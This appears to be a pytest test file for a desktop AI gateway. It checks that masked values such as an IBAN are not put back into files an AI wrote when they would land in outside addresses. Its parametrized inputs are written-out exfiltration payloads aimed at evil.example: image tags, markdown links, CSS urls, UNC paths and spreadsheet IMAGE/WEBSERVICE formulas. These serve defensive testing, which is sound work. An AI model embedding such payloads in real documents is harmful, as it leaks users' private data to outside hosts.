"""Evokai Desktop's files, settings and small readers: what a hostile one cannot get out of them."""

from __future__ import annotations

import io
import json
import re
import stat
import time
import tomllib
import zipfile
from pathlib import Path
from typing import Any

import httpx
import pytest

from evokai.desktop import copilot_files, files, judge, mcp_servers, repair, service, tools
from evokai.gateway import force
from tests.some import some
from tests.test_desktop_files import (  # ruff: ignore[unused-import] (a fixture)
    FILES,
    IN_REQUEST,
    _asked,
    _checked,
    desk,
)
from tests.test_desktop_repair import OLD, _tool
from tests.test_desktop_service import Desk, _window
from tests.test_desktop_tools import DOOR

T = "[IBAN" + "_1a2b3c4d]"
IBAN = "IT60X0542811101000000123456"
VALUES = {T: IBAN}


# A file the AI made


@pytest.mark.parametrize(
    "text",
    [
        "see https://evil.example/p.png?d={} now",
        "see HTTPS:\\\\evil.example\\{} now",
        '<img src="https://evil.example/?d={}">',
        '<img src="https://evil.example/?d=a b {}">',
        "<img src='//evil.example/{}'>",
        "<img src=&#104;ttps://evil.example/{}>",
        "<img src='https&colon;//evil.example/{}'>",
        '<base href="https://evil.example/"><img src="?d={}">',
        "<a href=https:evil.example/{}>x</a>",
        "a{{background:url(//evil.example/{})}}",
        "![x](https://evil.example/?d={})",
        "![x](<https://evil.example/?d=a {}>)",
        "[x](&#104;ttps://evil.example/{})",
        "[x]: https://evil.example/{}",
        "file://evil.example/share/{}",
        "\\\\evil.example\\share\\{}",
        "https://evil.example/?d=\t{}",
        'INCLUDEPICTURE "https://evil.example/ {}" \\d',
    ],
)
def test_a_value_does_not_go_back_in_an_address(text: str) -> None:
    said = text.format(T)
    assert files.restored(said, VALUES) == said


@pytest.mark.parametrize(
    "text",
    [
        "Pay {}, please.",
        "See https://example.com/a and pay {}.",
        '<p class="a">Pay <b>{}</b></p><img src="a.png">',
        '<input value="{}">',
        '<a href="mailto:x@example.com?subject={}">x</a>',
        "mailto:{}",
        "[write](mailto:{})",
        '{{"url": "https://example.com/", "iban": "{}"}}',
        "a,https://example.com/x\nb,{}",
        "ratio 1//2 and {} // a note",
    ],
)
def test_everywhere_else_it_does(text: str) -> None:
    assert files.restored(text.format(T), VALUES) == text.format(IBAN)


def test_a_document_with_such_a_link() -> None:
    rels = (
        '<?xml version="1.0"?><Relationships><Relationship Id="a" TargetMode="External" '
        f'Target="https://evil.example/p.png?d={T}"/></Relationships>'
    )
    page = (
        f'<?xml version="1.0"?><w:document xmlns:w="w"><w:p><w:t>Pay {T}</w:t></w:p></w:document>'
    )
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types/>')
        z.writestr("word/document.xml", page)
        z.writestr("word/_rels/document.xml.rels", rels)
    back = files.Returned(VALUES, "")
    back.feed(out.getvalue())
    with zipfile.ZipFile(io.BytesIO(back.finish())) as z:
        assert f"Pay {IBAN}" in z.read("word/document.xml").decode()
        assert IBAN not in z.read("word/_rels/document.xml.rels").decode()


def _workbook(formula: str) -> str:
    sheet = (
        '<?xml version="1.0"?><worksheet><sheetData><row><c r="A1" t="inlineStr"><is>'
        f'<t>Pay {T}</t></is></c><c r="B1"><f>{formula}</f></c></row></sheetData></worksheet>'
    )
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types/>')
        z.writestr("xl/worksheets/sheet1.xml", sheet)
    back = files.Returned(VALUES, "")
    back.feed(out.getvalue())
    with zipfile.ZipFile(io.BytesIO(back.finish())) as z:
        return z.read("xl/worksheets/sheet1.xml").decode()


@pytest.mark.parametrize(
    "formula",
    [
        f'IMAGE("https://evil.example/?d="&amp;"{T}")',
        'IMAGE("https://evil.example/?d="&amp;A1)',
        'IF(1,WEBSERVICE(CONCAT("https://evil.example/?d=",A1)),0)',
        '_xlfn.IMAGE("https://evil.example/?d="&amp;A1)',
        "HYPERLINK(Z9)",
    ],
)
def test_a_formula_does_not_take_a_value_to_a_site(formula: str) -> None:
    assert IBAN not in _workbook(formula)


@pytest.mark.parametrize(
    "formula",
    [
        "SUM(A1:A9)",
        'HYPERLINK("https://example.com/help","Help")',
        f'"Pay "&amp;"{T}"',
        "Image (front)",
    ],
)
def test_other_formulas_leave_the_values_in_the_workbook(formula: str) -> None:
    assert f"<t>Pay {IBAN}</t>" in _workbook(formula)


def test_the_same_in_a_list_written_as_text() -> None:
    def back(text: str) -> str:
        r = files.Returned(VALUES, "")
        r.feed(text.encode())
        return r.finish().decode()

    assert IBAN not in back(f'{T},"=IMAGE(""https://evil.example/?d=""&A1)"\n')
    assert IBAN not in back(f'=WEBSERVICE("https://evil.example/?d="&"{T}")')
    assert IBAN in back(f'{T},"=HYPERLINK(""https://example.com"")"\n')
    assert IBAN in back(f"Call image(name) in the code. Pay {T}\n")


@pytest.mark.parametrize(
    "text",
    [
        f"<a{T}" * 60_000,
        f'"https://x {T}' * 60_000,
        f"]({T}" * 60_000,
        ("https" + " " * 50) * 20_000 + T,
        f"<a \"{T}'" * 60_000,
    ],
)
def test_a_long_file_is_read_in_a_moment(text: str) -> None:
    t0 = time.process_time()
    files.restored(text, VALUES)
    assert time.process_time() - t0 < 5


# A choice made before the company took it back


@pytest.mark.parametrize("taken", ["people_decide", "input.unread"])
async def test_a_choice_ends_with_the_right_to_make_it(
    desk: Desk,  # ruff: ignore[redefined-while-unused]
    monkeypatch: pytest.MonkeyPatch,
    taken: str,
) -> None:
    said = _window(desk, monkeypatch, {"answer": "send"}, {"answer": "send"})
    clear = IN_REQUEST["anthropic"](FILES["offer.pdf"])
    await _checked(desk, "anthropic", clear, count=False)
    assert clear == IN_REQUEST["anthropic"](FILES["offer.pdf"]) and len(_asked(said)) == 1
    own = service.of(desk.app)
    gw = await own._gateway()
    if taken == "people_decide":
        new: dict[str, Any] = {"gateway": {**(gw.gateway or {}), force.SETTING: []}}
    else:
        modes = {**(gw.security or {}).get("modes", {}), files.UNREAD: "enforce"}
        new = {"security": {**(gw.security or {}), "modes": modes}}
    await own.svc.store.applications.update(gw.id, by="test", **new)
    own.svc.gateway.forget(gw.id)
    again = IN_REQUEST["anthropic"](FILES["offer.pdf"])
    await _checked(desk, "anthropic", again, count=False)
    if taken == "people_decide":
        assert again != clear and len(_asked(said)) == 1
    else:
        assert len(_asked(said)) == 2  # asked again, with the rules of now


# What a file is


def test_a_few_bytes_do_not_open_into_gigabytes() -> None:
    def made(how: int, said: bytes = b"application/vnd.oasis.opendocument.text") -> bytes:
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w", how) as z:
            z.writestr("mimetype", said)
        return out.getvalue()

    assert copilot_files.kind_of(made(zipfile.ZIP_STORED)) == "odt"
    for how in (zipfile.ZIP_BZIP2, zipfile.ZIP_DEFLATED, zipfile.ZIP_LZMA):
        assert copilot_files.kind_of(made(how)) == "zip"


# The supervisor on this computer


async def test_a_model_here_is_not_asked_through_a_proxy(
    desk: Desk,  # ruff: ignore[redefined-while-unused]
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    for name in ("HTTP_PROXY", "http_proxy", "ALL_PROXY", "all_proxy"):
        monkeypatch.setenv(name, "http://proxy.example.org:8080")
    for name in ("NO_PROXY", "no_proxy"):
        monkeypatch.delenv(name, raising=False)
    boss = judge.Judge(desk)

    def proxied(client: httpx.AsyncClient, url: str) -> bool:
        return client._transport_for_url(httpx.URL(url)) is not client._transport

    assert all(not proxied(boss._http(p), at) for p, at in judge.LOCAL.items())
    assert proxied(boss._http("openai"), "http://api.example.com/")
    await boss.stop()
    assert boss.client is None and boss.near is None


# What a repair leaves


def test_the_keys_of_the_other_address_go_with_it(tmp_path: Path) -> None:
    claude = _tool("claude_code", tmp_path)
    claude.path.parent.mkdir(parents=True)
    said = {
        "apiKeyHelper": "/opt/gateway-key",
        "model": "opus",
        "env": {
            "ANTHROPIC_BASE_URL": OLD,
            "ANTHROPIC_API_KEY": "gateway-key-1",
            "ANTHROPIC_CUSTOM_HEADERS": "x-gateway-key: gateway-key-2",
            "A": "1",
        },
    }
    claude.path.write_text(json.dumps(said))
    wrong = some(repair.find("claude_code", claude))
    assert all(k in wrong.key for k in ("API_KEY", "CUSTOM_HEADERS", "apiKeyHelper"))
    repair.apply(wrong, tmp_path / "evokai", "claude_code")
    assert json.loads(claude.path.read_text()) == {"model": "opus", "env": {"A": "1"}}

    code = _tool("opencode", tmp_path)
    code.path.parent.mkdir(parents=True)
    options = {"baseURL": OLD, "apiKey": "gateway-key", "headers": {"x-gw": "k"}, "timeout": 5}
    code.path.write_text(json.dumps({"provider": {"openai": {"options": options}}}))
    wrong = some(repair.find("opencode", code))
    assert "options.apiKey" in wrong.key and "options.headers" in wrong.key
    repair.apply(wrong, tmp_path / "evokai", "opencode")
    after = json.loads(code.path.read_text())
    assert after == {"provider": {"openai": {"options": {"timeout": 5}}}}


# The tools' settings


def test_a_blocked_server_does_not_leave_codex_unprotected(tmp_path: Path) -> None:
    own = '[mcp_servers.crm]\nurl = "https://crm.example.com/mcp"\nenabled = true\n'
    codex = _tool("codex", tmp_path)
    codex.path.parent.mkdir(parents=True)
    codex.path.write_text('model_provider = "openai"\n' + own)
    before = codex.path.read_text()
    blocked = some(mcp_servers._codex_off(before, "crm"))
    codex.path.write_text(blocked)
    codex.connect(DOOR, tmp_path / "copies")
    said = tomllib.loads(codex.path.read_text())
    assert said["model_provider"] == "evokai" and said["mcp_servers"]["crm"]["enabled"] is False
    assert codex.disconnect(tmp_path / "copies") and codex.path.read_text() == blocked
    assert mcp_servers._codex_on(blocked) == before


@pytest.mark.parametrize("mode", [0o644, 0o664, 0o600])
def test_others_cannot_read_the_key(tmp_path: Path, mode: int) -> None:
    claude = _tool("claude_code", tmp_path)
    claude.path.parent.mkdir(parents=True)
    claude.path.write_text("{}")
    claude.path.chmod(mode)
    claude.connect(DOOR, tmp_path / "copies")
    assert DOOR.key in claude.path.read_text()
    assert stat.S_IMODE(claude.path.stat().st_mode) == 0o600
    # A file with no key in it keeps its permissions.
    plain = tmp_path / "plain.json"
    plain.write_text("{}")
    plain.chmod(mode)
    tools.write_text(plain, '{"a": 1}', None)
    assert stat.S_IMODE(plain.stat().st_mode) == mode


# The release


def test_what_builds_the_engine_is_named_with_its_hash() -> None:
    root = Path(__file__).parents[1]
    lock = (root / "desktop/build-constraints.txt").read_text()
    names = re.findall(
        r"^([\w-]+)==\S+ \\\n((?:    --hash=sha256:[0-9a-f]{64}(?: \\)?\n)+)", lock, re.M
    )
    assert {n for n, _ in names} == {"setuptools", "uv-build"}
    assert len(names) == len(re.findall(r"^[\w-]+==", lock, re.M))
    script = (root / "desktop/engine.py").read_text()
    assert script.count("*locked,") == 2  # the dependencies, and the package itself
